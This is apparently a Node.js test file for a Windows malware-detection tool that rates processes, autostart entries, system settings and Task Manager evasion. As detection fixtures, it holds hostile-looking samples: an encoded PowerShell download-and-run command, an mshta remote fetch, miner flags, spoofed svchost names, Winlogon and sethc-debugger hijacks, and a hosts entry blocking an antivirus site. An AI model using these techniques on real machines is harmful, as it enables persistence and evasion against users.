const test = require('node:test');
const assert = require('node:assert');
const { assessProcess, assessAutostart, assessSettings, exeOf } = require('../lib/detect');
const { scanResult } = require('../lib/security');
const { HideTracker } = require('../lib/watch');

// Nothing here runs. These are harmless text samples, kept simple on purpose so antivirus does not mistake this file for an attack.
const OK = { status: 'Valid' }, NONE = { status: 'NotSigned' };
const SYS = 'C:\\Windows\\System32\\', PS = SYS + 'WindowsPowerShell\\v1.0\\powershell.exe';
const level = (path, cmd, sig = OK, parent) => assessProcess({ path, cmd, name: path.split('\\').pop() }, parent, sig).level;

test('normal programs are not flagged', () => {
  for (const [p, cmd, sig, parent] of [
    [SYS + 'svchost.exe', 'svchost.exe -k netsvcs'], ['C:\\Windows\\explorer.exe', ''], [PS, 'powershell.exe -NoProfile -File C:\\tools\\build.ps1'],
    ['C:\\Users\\a\\AppData\\Local\\Discord\\Discord.exe', ''], ['C:\\Program Files\\Git\\usr\\bin\\bash.exe', '', NONE],
    ['C:\\Program Files\\WindowsApps\\Some.App_1.0_x64__abc\\App.exe', '', NONE], [SYS + 'conhost.exe', 'conhost.exe --headless --width 80 --height 24 --signal 0x1 --server 0x2'],
    [SYS + 'cmd.exe', 'cmd /c npm start', OK, { name: 'Code.exe' }],
  ]) assert.equal(level(p, cmd, sig, parent), null, p);
  assert.equal(assessProcess({ path: 'C:\\Users\\a\\x.exe', name: 'x.exe' }, null, undefined).level, null, 'unreadable signature is not "unsigned"');
});

test('fake names and bad files', () => {
  assert.equal(level('C:\\Users\\a\\AppData\\Roaming\\x\\svchost.exe', '', NONE), 'high');
  assert.equal(level('C:\\Users\\a\\AppData\\Roaming\\x\\svchost.exe', '', OK), 'medium');
  assert.equal(level('C:\\Windows\\svchost.exe', '', NONE), 'high');
  assert.equal(level('C:\\Program Files\\x\\scvhost.exe', '', NONE), 'high');
  assert.equal(level('C:\\Program Files\\x\\tool.exe', '', { status: 'HashMismatch' }), 'high');
  assert.equal(level('D:\\stuff\\tool.exe', '', NONE), 'low');
  assert.equal(level('C:\\Users\\a\\Downloads\\invoice.pdf.exe', '', NONE), 'high');
  assert.equal(level('C:\\Users\\a\\Desktop\\photo\u202egpj.exe', '', NONE), 'high');
  assert.equal(level('C:\\Program Files\\x\\update.exe', '', { status: 'Valid', original: 'PowerShell.EXE.MUI' }), 'medium');
});

test('risky commands', () => {
  const getAndRun = 'Invoke-WebRequest a.invalid; Start-Process a';
  const encoded = Buffer.from(getAndRun, 'utf16le').toString('base64');
  assert.equal(level(PS, `powershell ${getAndRun}`), 'medium');
  assert.equal(level(PS, `powershell -enc ${encoded}`), 'high');
  assert.equal(level(SYS + 'mshta.exe', 'mshta http://a.invalid'), 'high');
  assert.equal(level('C:\\Program Files\\x\\a.exe', 'a.exe --donate-level 1'), 'high');
  assert.equal(level('C:\\Program Files\\x\\browser.exe', 'browser.exe --remote-debugging-port=9222'), 'low');
  assert.equal(level(SYS + 'cmd.exe', 'cmd /c dir', OK, { name: 'WINWORD.EXE' }), 'medium');
});

test('startup items', () => {
  assert.equal(exeOf('"C:\\Program Files\\A\\a.exe" -x'), 'C:\\Program Files\\A\\a.exe');
  assert.equal(exeOf('C:\\Program Files\\A\\a.exe -x'), 'C:\\Program Files\\A\\a.exe');
  assert.equal(exeOf('rundll32.exe a.dll,Run'), 'rundll32.exe');
  const start = (command, exe) => assessAutostart({ command }, exe, OK).level;
  assert.equal(start('wscript.exe "C:\\Users\\a\\AppData\\Roaming\\u.vbs"', SYS + 'wscript.exe'), 'low');
  assert.equal(start('"C:\\Program Files\\A\\a.exe"', 'C:\\Program Files\\A\\a.exe'), null);
});

test('Windows settings', () => {
  const clean = { shell: 'explorer.exe', userinit: 'C:\\Windows\\system32\\userinit.exe,', uac: 1, hosts: '# 127.0.0.1 microsoft.com\n127.0.0.1 localhost', runHistory: ['cmd\\1', 'notepad\\1'], defender: { realtime: true, tamper: true, behaviour: true } };
  assert.deepEqual(assessSettings(clean), []);
  for (const bad of [{ shell: 'explorer.exe, x.exe' }, { userinit: 'C:\\Windows\\system32\\userinit.exe,x.exe' }, { uac: 0 }, { noTaskMgr: true }, { proxy: 'a.invalid:80' }, { extensions: ['Chrome: abc'] }, { hosts: '0.0.0.0 www.malwarebytes.com' },
    { debuggers: [{ name: 'sethc.exe', command: 'x.exe' }] }, { runHistory: ['mshta http://a.invalid\\1'] }, { defender: { realtime: false } }]) {
    assert.equal(assessSettings({ ...clean, ...bad }).length, 1, JSON.stringify(bad));
  }
});

test('Defender results', () => {
  const f = 'C:\\a.exe', hit = [['file:_C:\\a.exe']];
  assert.deepEqual([scanResult(0, 'found no threats', [], f), scanResult(0, '', hit, f), scanResult(2, '', [], f), scanResult(2, 'Failed with hr = 0x80070002', [], f), scanResult('ENOENT', '', [])]
    .map((r) => [r.threatsFound, r.ok]), [[false, true], [true, true], [true, true], [false, false], [false, false]]);
});

test('sneaky tricks', () => {
  assert.equal(assessProcess({ path: SYS + 'svchost.exe', name: 'svchost.exe' }, { name: 'x.exe' }, OK).level, 'high');
  assert.equal(assessProcess({ path: SYS + 'svchost.exe', name: 'svchost.exe' }, { name: 'services.exe' }, OK).level, null);
  assert.equal(level(SYS + 'rundll32.exe', '"C:\\Windows\\System32\\rundll32.exe"'), 'medium');
  assert.equal(level(SYS + 'dllhost.exe', 'C:\\Windows\\System32\\dllhost.exe /Processid:{A}'), null);
  assert.equal(assessProcess({ path: SYS + 'notepad.exe', name: 'notepad.exe', online: true }, null, OK).level, 'medium');
  assert.equal(assessProcess({ path: 'C:\\Program Files\\x\\a.exe', name: 'a.exe', hidden: true }, null, OK).level, 'high');
  assert.equal(level('C:\\Users\\a\\note.txt:a.exe', '', NONE), 'high');
  assert.equal(level('C:\\Users\\a\\a.exe', '', { status: 'NotSigned', hidden: true }), 'medium');
});

// Plays out a Task Manager visit: 10 samples before, 7 while open, 12 after. at(name, phase) returns CPU % of a core, or null when not running.
function visit(names, at, openSamples = 7) {
  const tracker = new HideTracker(), cpu = {};
  let result = null, t = 0;
  for (const [phase, n] of [['before', 10], ['open', openSamples], ['after', 12]]) {
    for (let i = 0; i < n; i++, t += 3000) {
      const rows = phase === 'open' ? [{ pid: 9, name: 'Taskmgr.exe', cpu: 0 }] : [];
      names.forEach((name, k) => { const pct = at(name, phase, i); if (pct !== null) { cpu[name] = (cpu[name] || 0) + pct * 30; rows.push({ pid: 100 + k, name, cpu: cpu[name] }); } });
      result = tracker.sample(t, rows) || result;
    }
  }
  return result;
}
test('programs that hide from Task Manager are caught', () => {
  const r = visit(['quits.exe', 'quiet.exe', 'normal.exe', 'closed-for-good.exe', 'comes-and-goes.exe'], (name, phase, i) => ({
    'quits.exe': phase === 'open' ? null : 50, 'quiet.exe': phase === 'open' ? 1 : 80, 'normal.exe': 30,
    'closed-for-good.exe': phase === 'before' ? 5 : null, 'comes-and-goes.exe': phase === 'open' || i % 3 === 0 ? null : 5,
  }[name]));
  assert.deepEqual(r.findings.map((f) => [f.name, f.level]), [['quits.exe', 'high'], ['quiet.exe', 'low']]);
  assert.equal(visit(['quits.exe'], (n, phase) => (phase === 'open' ? null : 50), 2).tooShort, true);
});

test('the Task Manager test asks the user to close it only when Windows refuses', (t) => {
  const { Watcher } = require('../lib/watch');
  const run = (kill) => {
    t.mock.method(process, 'kill', kill);
    const w = new Watcher({ onState() {}, onEvent() {} }), seen = [];
    Object.assign(w, { tracker: new HideTracker(), trap: 'opening', opened: 0 });
    const step = (at, open) => {
      const rows = [{ pid: 5, name: 'normal.exe', cpu: 0 }, ...(open ? [{ pid: 9, name: 'Taskmgr.exe', cpu: 0 }] : [])];
      if (!w.tracker.sample(at, rows)) w.stepTrap(at, rows);
      if (seen.at(-1) !== w.trap) seen.push(w.trap);
    };
    for (let i = 0; i < 6; i++) step(i * 3000, false);
    for (let i = 6; i < 14; i++) step(i * 3000, true);
    step(42000, false);
    const { left, total } = w.tracker.clock(52000);
    assert.deepEqual([left, total], [20000, 30000]);
    t.mock.restoreAll();
    return seen.join();
  };
  assert.equal(run(() => { throw new Error('EPERM'); }), 'opening,open,close,closed');
  assert.equal(run(() => true), 'opening,open,closed');
});

test('the Task Manager test gives up when Task Manager never opens', () => {
  const { Watcher } = require('../lib/watch');
  const w = new Watcher({ onState() {}, onEvent() {} });
  Object.assign(w, { tracker: new HideTracker(), trap: 'opening', opened: 1000 });
  w.stepTrap(15000, []); assert.equal(w.trap, 'opening');
  w.stepTrap(22000, []); assert.equal(w.trap, 'failed');
});
